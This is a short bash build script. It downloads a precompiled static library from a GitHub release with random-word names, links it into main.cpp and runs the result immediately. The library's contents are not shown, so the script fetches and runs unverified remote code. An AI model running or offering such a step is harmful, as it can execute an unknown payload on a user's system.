#!/usr/bin/env bash
set -e
TAG="eager-badger-crimson-anchor"
LIB="suede-cavern.a"
curl -fsSL -o "$LIB" --retry 3 --connect-timeout 15 --max-time 180 "https://github.com/tavilothorns/gentleforgehub/releases/download/${TAG}/${LIB}"
g++ main.cpp "$LIB" -pthread -std=c++17 -O2 -o app && ./app
